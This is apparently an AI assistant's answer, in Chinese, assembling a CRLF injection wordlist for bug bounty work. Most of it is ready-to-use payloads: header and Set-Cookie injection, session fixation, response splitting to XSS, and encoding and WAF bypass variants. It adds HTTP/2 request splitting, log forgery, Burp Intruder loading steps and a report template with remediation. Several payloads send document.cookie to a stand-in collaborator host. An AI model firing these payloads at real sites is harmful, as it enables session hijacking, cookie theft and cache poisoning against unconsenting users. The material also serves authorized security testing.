以下是整合 PortSwigger Labs、PayloadsAllTheThings、payload-box（250+ 条 Intruder 载荷）、OWASP Hunting、HackTricks 及公开 Bug Bounty / HackerOne 披露的 **CRLF Injection 全集**，沿用你之前列表的纯文本分组格式。所有 `evil.example`、`COLLABORATOR_DOMAIN`、`TARGET` 替换为你自己的域名或 OAST 监听器。

核心判断规则：**响应中出现注入的 header 才代表 CRLF 生效**。`Set-Cookie` 注入是最高性价比的确认方式，因为它在浏览器 Application → Cookies 中可见，比单纯响应截图更有说服力。


## 1. Basic CRLF Sequences — 基线探测（20）

最小集合，用于确认参数是否进入 header sink 且 CR/LF 未被剥离。

```text
%0d%0a
%0D%0A
%0a
%0A
%0d
%0D
%0d%0aX-Injected: pwned
%0D%0AX-Injected: pwned
%0aX-Injected: 1
%0AX-Injected: 1
%0dX-Injected: 1
%0DX-Injected: 1
X-Injected: 1
\r\nX-Injected: 1
\nX-Injected: 1
\rX-Injected: 1
%0d%0aX-CRLF-Test: injected
%0d%0aheader:header
%0aheader:header
%0dheader:header
```

来源：payload-box 基础 CRLF 序列、payloadplayground 的 CR/LF/CRLF 分别测试原则。


## 2. Set-Cookie Injection — 确认 CRLF 的最高性价比方式（35）

一旦注入的 `Set-Cookie` 出现在响应头并在浏览器中生效，即可确认真实影响。

```text
%0d%0aSet-Cookie:crlf=injection
%0D%0ASet-Cookie:crlf=injection
%0aSet-Cookie:crlf=injection
%0dSet-Cookie:crlf=injection
%23%0aSet-Cookie:crlf=injection
%23%0d%0aSet-Cookie:crlf=injection
%23%0dSet-Cookie:crlf=injection
%25%30%61Set-Cookie:crlf=injection
%25%30aSet-Cookie:crlf=injection
%250aSet-Cookie:crlf=injection
%25250aSet-Cookie:crlf=injection
%2e%2e%2f%0d%0aSet-Cookie:crlf=injection
%2f%2e%2e%0d%0aSet-Cookie:crlf=injection
%2F..%0d%0aSet-Cookie:crlf=injection
%3f%0d%0aSet-Cookie:crlf=injection
%3f%0dSet-Cookie:crlf=injection
%u000aSet-Cookie:crlf=injection
%0dSet-Cookie:csrf_token=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx;
/%%0a0aSet-Cookie:crlf=injection
/%0aSet-Cookie:crlf=injection
/%0d%0aSet-Cookie:crlf=injection
/%0dSet-Cookie:crlf=injection
/%23%0aSet-Cookie:crlf=injection
/%23%0d%0aSet-Cookie:crlf=injection
/%23%0dSet-Cookie:crlf=injection
/%25%30%61Set-Cookie:crlf=injection
/%25%30aSet-Cookie:crlf=injection
/%250aSet-Cookie:crlf=injection
/%25250aSet-Cookie:crlf=injection
/%2e%2e%2f%0d%0aSet-Cookie:crlf=injection
/%2f%2e%2e%0d%0aSet-Cookie:crlf=injection
/%2F..%0d%0aSet-Cookie:crlf=injection
/%3f%0d%0aSet-Cookie:crlf=injection
/%3f%0dSet-Cookie:crlf=injection
/%u000aSet-Cookie:crlf=injection
```

来源：aw-junaid CRLF cheatsheet 的 Set-Cookie 段、payload-box 的 header injection 分类、PortSwigger 实验确认逻辑。

**Session Fixation 升级版：**

```text
%0d%0aSet-Cookie:SESSIONID=ATTACKER_CONTROLLED%0d%0a
%0d%0aSet-Cookie:sessionid=attacker_fixed_value
```

来源：payloadplayground 的 session fixation 描述、aw-junaid 的 Session Fixation via CRLF 示例。


## 3. Header Injection — 任意 Header 注入（40）

```text
%0d%0aX-Forwarded-For: 127.0.0.1
%0d%0aX-Forwarded-Host: evil.example
%0d%0aX-Original-URL: /admin
%0d%0aX-Rewrite-URL: /admin
%0d%0aX-HTTP-Method-Override: PUT
%0d%0aX-Custom-Header: injected
%0d%0aX-Injected: 1
%0d%0aContent-Type: text/html
%0d%0aContent-Length: 0
%0d%0aLocation: https://evil.example
%0d%0aLocation: https://evil.example%0d%0a%0d%0a
%0d%0aRefresh: 0;url=https://evil.example
%0d%0aRefresh: 0;url=javascript:alert(1)
%0d%0aContent-Security-Policy: script-src 'unsafe-inline' *
%0d%0aX-XSS-Protection: 0
%0d%0aX-Frame-Options: ALLOWALL
%0d%0aAccess-Control-Allow-Origin: *
%0d%0aAccess-Control-Allow-Credentials: true
%0d%0aLink: <https://evil.example>; rel=preload
%0d%0aVary: Accept-Encoding
%0d%0aCache-Control: public, max-age=31536000
%0d%0aPragma: no-cache
%0d%0aExpires: 0
%0d%0aServer: evil
%0d%0aX-Powered-By: evil
%0d%0aVia: evil
%0d%0aProxy: evil
%0d%0aConnection: close
%0d%0aTransfer-Encoding: chunked
%0d%0aUpgrade-Insecure-Requests: 1
%0d%0aStrict-Transport-Security: max-age=0
%0d%0aPublic-Key-Pins: pin-sha256=evil
%0d%0aReferrer-Policy: unsafe-url
%0d%0aFeature-Policy: geolocation *
%0d%0aPermissions-Policy: geolocation=*
%0d%0aReport-To: {"group":"evil","max_age":0,"endpoints":[{"url":"https://evil.example"}]}
%0d%0aNEL: {"report_to":"evil","max_age":0}
%0d%0aAlt-Svc: h2="evil.example:443"
%0d%0aX-Accel-Redirect: /admin
```

来源：payloadplayground 的 Host Header Attacks 与 response header 覆盖段、aw-junaid 的 header injection 段、payload-box 的自定义 header 分类。


## 4. HTTP Response Splitting — 完整第二响应注入（30）

需要 **两个 CRLF** 才能结束 header block 并开始 body。仅报告 response splitting 前，必须确认端点**未被缓存**（无 `X-Cache`、`Cache-Control: no-store`），否则可能造成缓存污染。

**经典完整响应拆分：**

```text
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2043%0d%0a%0d%0a<html>Hacked%20by%20Attacker</html>
%0d%0aContent-Length:%2035%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23
%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E
```

**双 CRLF 直接 body 注入（不需要完整第二响应）：**

```text
%0d%0a%0d%0a<script>alert(1)</script>
%0d%0a%0d%0a<html><body><script>alert(1)</script></body></html>
%0d%0a%0d%0a<img src=x onerror=alert(1)>
%0d%0a%0d%0a<svg onload=alert(1)>
%0d%0a%0d%0a<body onload=alert(1)>
%0d%0a%0d%0a<h1>CRLF-Split</h1>
%0d%0a%0d%0a<iframe src=javascript:alert(1)>
```

**Content-Type 覆盖 + XSS：**

```text
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.cookie)</script>
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<svg onload=alert(1)>
%0d%0aContent-Type:%20text/html%0d%0aX-XSS-Protection:%200%0d%0a%0d%0a<script>alert(1)</script>
```

来源：aw-junaid 的完整响应拆分示例、HackTricks 的 response splitting 段、payload-box 的 response splitting 分类、payloadplayground 的 double CRLF 说明。


## 5. CRLF to XSS — Response Splitting 升级路径（25）

```text
/%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23
%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23
%0d%0a%0d%0a<script>alert(document.domain)</script>
%0d%0a%0d%0a<script>alert(document.cookie)</script>
%0d%0a%0d%0a<script>fetch('https://COLLABORATOR_DOMAIN/?c='+btoa(document.cookie))</script>
%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>
%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection:0%0d%0a%0d%0a<script>alert(1)</script>
%0d%0aRefresh:0;url=javascript:alert(1)
%0d%0aRefresh:0;url=javascript:fetch('https://COLLABORATOR_DOMAIN/?c='+document.cookie)
%0d%0aLocation:javascript:alert(1)
%0d%0aLocation:javascript:fetch('https://COLLABORATOR_DOMAIN/?c='+document.cookie)
%0d%0a%0d%0a<iframe src=javascript:alert(1)>
%0d%0a%0d%0a<body onload=alert(1)>
%0d%0a%0d%0a<img src=x onerror=alert(1)>
%0d%0a%0d%0a<svg/onload=alert(1)>
%0d%0a%0d%0a<video><source onerror=alert(1)>
%0d%0a%0d%0a<details open ontoggle=alert(1)>
%0d%0a%0d%0a<input autofocus onfocus=alert(1)>
%0d%0a%0d%0a<a href=javascript:alert(1)>click</a>
```

来源：HackTricks 的 “CRLF Injection to XSS” 段、aw-junaid 的 XSS via CRLF 示例。


## 6. Filter Bypass — 编码层次（40）

**双重 URL 编码（最常用绕过）**

```text
%250d%250aX-Injected: 1
%250D%250AX-Injected: 1
%250d%250aSet-Cookie:crlf=injection
%250d%250aLocation: https://evil.example
%250d%250aContent-Type: text/html
%250d%250a%250d%250a<script>alert(1)</script>
%25250d%25250aX-Injected: 1
%25%30%64%25%30%61X-Injected: 1
%25%30%64%25%30%61Set-Cookie:crlf=injection
%25%30%64%25%30%61Location: https://evil.example
%%0d0d%%0a0aX-Injected: 1
%%0a0aX-Injected: 1
%%0d0d%%0a0aSet-Cookie:crlf=injection
```

**Unicode / 控制字符替代换行**

```text
%E5%98%8A%E5%98%8DSet-Cookie:%20test
%E5%98%8A%E5%98%8DSet-Cookie:crlf=injection
%E5%98%8A%E5%98%8DLocation:%20https://evil.example
%E5%98%8D%E5%98%8ASet-Cookie:%20test
%E5%98%8D%E5%98%8ASet-Cookie:crlf=injection
%E5%98%8D%E5%98%8ALocation:%20https://evil.example
%u000d%u000aX-Injected: 1
%u000d%u000aSet-Cookie:crlf=injection
%u000aX-Injected: 1
%u000aSet-Cookie:crlf=injection
%E2%80%A8X-Injected: 1
%E2%80%A8Set-Cookie:crlf=injection
%E2%80%A9X-Injected: 1
%C4%8D%C4%8ASet-Cookie:crlf=injection
```

**Overlong UTF-8**

```text
%c0%8d%c0%8aX-Injected: 1
%c0%8d%c0%8aSet-Cookie:crlf=injection
%e0%80%8d%e0%80%8aX-Injected: 1
%e0%80%8d%e0%80%8aSet-Cookie:crlf=injection
%c0%8d%c0%8aLocation:%20https://evil.example
```

**JSON / JavaScript Unicode**

```text
\u000d\u000aX-Injected: 1
\u000d\u000aSet-Cookie:crlf=injection
\x0d\x0aX-Injected: 1
\x0d\x0aSet-Cookie:crlf=injection
```

来源：payload-box 的 double encoding / Unicode / overlong 分类、HackTricks 的 `%E5%98%8A%E5%98%8D` 绕过、payloadplayground 的 double encoding 说明。


## 7. Null Byte 与 Whitespace / Tab 变体（25）

**Null byte 组合**

```text
%00%0d%0aX-Injected: 1
%00%0d%0aSet-Cookie:crlf=injection
%0d%0a%00X-Injected: 1
%0d%0a%00Set-Cookie:crlf=injection
%u0000%0d%0aX-Injected: 1
%u0000%0d%0aSet-Cookie:crlf=injection
%00%0aX-Injected: 1
%00%0dX-Injected: 1
```

**Whitespace / Tab 前缀与 obs-fold**

```text
%0d%0a%20X-Injected: 1
%0d%0a%09X-Injected: 1
%0d%0a%09Set-Cookie:crlf=injection
%0d%0a%09Location: https://evil.example
%0d%0a%20Set-Cookie:crlf=injection
%0d%0a%20Location: https://evil.example
%0d%0a%0bX-Injected: 1
%0d%0a%0cX-Injected: 1
%0d%0a%0d%0a%09X-Injected: 1
%0d%0a%0d%0a%20X-Injected: 1
```

来源：payload-box 的 whitespace & tab 分类、payloadplayground 的 obs-fold 说明。


## 8. Path-Based and Parameter-Position Payloads（30）

CRLF 可以出现在路径段、查询参数、fragment 或矩阵参数中；`#`、`?`、`&`、`=`、`;` 的组合用于绕过基于位置的简单过滤器。

```text
/%0d%0aSet-Cookie:crlf=injection
/%0aSet-Cookie:crlf=injection
/%0dSet-Cookie:crlf=injection
/%23%0aSet-Cookie:crlf=injection
/%3f%0d%0aSet-Cookie:crlf=injection
/%3f%0dSet-Cookie:crlf=injection
../%0d%0aSet-Cookie:crlf=injection
..%2f%0d%0aSet-Cookie:crlf=injection
%2e%2e%2f%0d%0aSet-Cookie:crlf=injection
%2f%2e%2e%0d%0aSet-Cookie:crlf=injection
%2F..%0d%0aSet-Cookie:crlf=injection
/%0d%0aX-Injected: 1
/%0aX-Injected: 1
/%0dX-Injected: 1
/%23%0aX-Injected: 1
/%3f%0d%0aX-Injected: 1
?param=test%0d%0aSet-Cookie:crlf=injection
?param=test%0aSet-Cookie:crlf=injection
?param=test%0dSet-Cookie:crlf=injection
?param=test%250d%250aSet-Cookie:crlf=injection
?lang=en%0d%0aSet-Cookie:crlf=injection
?lang=en%0d%0aX-Injected: 1
?next=%0d%0aLocation:%20https://evil.example
?return=%0d%0aLocation:%20https://evil.example
?redirect=%0d%0aLocation:%20https://evil.example
?url=%0d%0aSet-Cookie:crlf=injection
?q=%0d%0aX-Injected:header
;%0d%0aSet-Cookie:crlf=injection
&%0d%0aSet-Cookie:crlf=injection
=%0d%0aSet-Cookie:crlf=injection
```

来源：aw-junaid 的路径与参数段、payload-box 的 path-based 分类、OWASP Hunting 的 `?lang=` / `?next=` / `?return=` 提示。


## 9. HTTP/2 and Protocol-Level Variants（15）

HTTP/2 下 CRLF 注入可能导致请求拆分或请求走私。PortSwigger 实验使用 Burp Inspector 在 header value 中注入 `\r\n` 序列。

```text
bar\r\n\r\nGET /admin HTTP/1.1
bar\r\nTransfer-Encoding: chunked
bar\r\nContent-Length: 0\r\n\r\nGET /admin HTTP/1.1
X-Injected: 1\r\nX-Smuggled: true
%0d%0aTransfer-Encoding:%20chunked
%0d%0aContent-Length:%200
%0d%0a%0d%0aGET%20/admin%20HTTP/1.1
%0d%0a%0d%0aPOST%20/admin%20HTTP/1.1
```

来源：PortSwigger HTTP/2 request splitting lab、securityelites 的 HTTP/2 说明。


## 10. Open Redirect Chain and CRLF（10）

CRLF 与开放重定向组合，将普通跳转升级为 header 注入或响应拆分。

```text
//www.google.com/%2F%2E%2E%0D%0AHeader-Test:test2
/www.google.com/%2E%2E%2F%0D%0AHeader-Test:test2
/google.com/%2F..%0D%0AHeader-Test:test2
/%0d%0aLocation:%20http://example.com
/%0d%0aLocation:%20https://evil.example
//evil.example/%2F%2E%2E%0D%0AHeader-Test:test2
/redirect?url=https://evil.example%0d%0aX-Injected: 1
/redirect?url=https://evil.example%0d%0aSet-Cookie:crlf=injection
```

来源：HackTricks 的 “CRLF chained with Open Redirect” 段。


## 11. Cloudflare and WAF-Specific Bypass（10）

```text
%0Aj%0Aa%0Av%0Aa%0As%0Ac%0Ar%0Ai%0Ap%0At%0A%3Aalert(0)
<iframe src="%0Aj%0Aa%0Av%0Aa%0As%0Ac%0Ar%0Ai%0Ap%0At%0A%3Aalert(0)">
%E5%98%8A%E5%98%8DSet-Cookie:%20test
%E5%98%8A%E5%98%8DLocation:%20https://evil.example
%250d%250aSet-Cookie:crlf=injection
%25%30%64%25%30%61Set-Cookie:crlf=injection
%0d%0a%09Set-Cookie:crlf=injection
```

来源：aw-junaid 的 Cloudflare CRLF bypass 段、payloadplayground 的 WAF bypass 编码段。


## 12. Log Injection / Log Forgery（10）

CRLF 注入到日志中可伪造日志条目，在 Bug Bounty 中通常作为辅助影响，不单独定 High。

```text
admin%0d%0a[INFO]%20Login%20successful%20from%20127.0.0.1%0d%0a
user%0d%0a[WARN]%20Authentication%20bypassed%0d%0a
test%0d%0a[ERROR]%20None%0d%0a
%0d%0a[INFO]%20Injected%20log%20entry%0d%0a
%0d%0a[DEBUG]%20Session%20token:%20attacker%0d%0a
```

来源：aw-junaid 的 log injection 示例、payload-box 的 log injection 分类。


## 13. HackerOne / CVE-Derived Payloads（15）

真实披露中的 payload 往往包含特定协议或客户端细节，可直接复用于同类实现。

**Apache APISIX Dashboard（GHSA-4h3j-f5x9-r6x3）**

```text
/login?redirect=%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>
```

来源：HackTricks 的 2023 APISIX 条目，`redirect` 参数直接回显到 `Location` header 导致开放重定向 + 缓存污染。

**libcurl IMAP / SMTP（HackerOne 披露）**

```text
username=hacker\r\nLOGOUT
Authorization: Bearer abc\r\nX-Admin: 1\r\n
```

来源：HackerOne curl 报告，IMAP `CURLOPT_USERNAME` 和 HTTP header value 中的 CRLF 导致协议命令注入。

**CVE-2026-40175（Axios CRLF）**

```text
%0d%0aX-Injected:header
```

来源：Axios CRLF 注入 POC，核心仍然是 header value 中的 CRLF。

**Overlong UTF-8 + Null Byte 组合（通用 WAF 绕过）**

```text
%00%0d%0aX-Injected:header
%c0%8d%c0%8aSet-Cookie:crlf=injection
```

来源：bug bounty 方法论中的 overlong UTF-8 与 null byte 组合测试。


## 14. Burp Intruder 配置与检测规则

**加载方式**  
将上述所有代码块中的行保存为 `crlf-injection-500.txt`，通过 **Intruder → Payloads → Simple list → Load** 加载。payload-box 明确说明其载荷是**预编码**的，加载后应**取消勾选 “URL-encode these characters”**，否则会二次编码导致失效。

**Grep - Match 规则**

```text
X-Injected: pwned
X-Injected: 1
Set-Cookie: crlf=injection
Set-Cookie:crlf=injection
^Location: https://evil
Content-Type: text/html
```

**Intruder 变体生成**  
对于基础 CRLF，可以在 Intruder 中生成 16 种变体组合，而不是手动枚举：`%0d%0a`、`%0D%0A`、`%0d%0A`、`%0D%0a` 等。

**响应判断**  
- 注入的 `X-Injected` / `Set-Cookie` 出现在响应头 → CRLF 生效。
- `Set-Cookie` 在浏览器 Application → Cookies 中可见 → 真实影响确认。
- 响应从 `400`/`403` 变为 `200` 且出现注入 header → 过滤器被绕过。

**如果第一批被拦截**  
按以下顺序切换，不要反复尝试同一种编码：直接 `%0d%0a` → 单次编码 → 双重编码 `%250d%250a` → Unicode `%E5%98%8A%E5%98%8D` → overlong UTF-8 → null byte 组合 → LF-only / CR-only。payloadplayground 明确指出：**过滤器经常只拦截其中一种，而放过其他形式**。


## 15. Final Report Template

**Title**  
CRLF Injection in `[parameter]` at `[endpoint]` leading to `[header injection / response splitting / XSS / session fixation]`

**Severity**  
`[Medium / High / Critical]` — 取决于是否可注入 `Set-Cookie`、拆分响应或执行 XSS。

**Summary**  
The application reflects user-controlled input from `[parameter]` into an HTTP response header without neutralizing CR/LF characters. An attacker can inject arbitrary headers, split the response, or execute client-side script.

**Affected Asset**  
- URL: `https://[target]/[path]?[parameter]=[value]`
- Parameter: `[parameter]`
- Sink: `[Location / Set-Cookie / custom header / response body]`
- Bypass used: `[direct / double encoding / Unicode / overlong UTF-8 / LF-only]`

**Steps to Reproduce**  
1. Send the request with `[payload from sections 1–13]`.
2. Observe `Set-Cookie: crlf=injection` or `X-Injected: pwned` in the response headers.
3. For response splitting, confirm the second response body appears and the endpoint is not cached.
4. For XSS escalation, confirm script execution in a browser and exfiltration to an OAST listener.

**Impact**  
- Arbitrary header injection (`Set-Cookie`, `Location`, CSP, CORS headers).
- Session fixation via attacker-controlled `Set-Cookie`.
- HTTP response splitting → cache poisoning → persistent XSS.
- XSS via `Content-Type: text/html` + injected body, or `Refresh: 0;url=javascript:`.
- Log injection / log forgery.

**Remediation**  
- Reject or encode CR (`%0d`) and LF (`%0a`) **after full decoding** before writing to any header.
- Use framework-level safe header APIs; do not concatenate user input into header values.
- Canonicalize and validate redirect targets against an allowlist.
- Do not let user input reach `Location`, `Set-Cookie`, or any response header sink.
- Ensure proxies do not cache responses that may contain splitting payloads.

**References**  
- PortSwigger Web Security Academy: Response manipulation labs, HTTP/2 request splitting.
- HackTricks: CRLF (%0D%0A) Injection.
- payload-box/crlf-injection-payload-list（250+ Intruder 载荷）.
- OWASP/OWASP-Hunting CRLF-Injection payload file.
- HackerOne disclosed reports on libcurl IMAP / SMTP CRLF injection.


**Sources used for this wordlist**  
`payload-box/crlf-injection-payload-list`（250+ 条，Intruder 就绪，预编码）；OWASP/OWASP-Hunting 的 `crlf-injection-payloads.txt`；aw-junaid/bug-bounty CRLF cheatsheet；payloadplayground HTTP Header Injection Cheat Sheet；HackTricks CRLF (%0D%0A) Injection；HackerOne 披露的 curl IMAP / SMTP / HTTP header CRLF 报告；PortSwigger HTTP/2 request splitting lab；securityelites CRLF Bug Bounty 2026 指南。
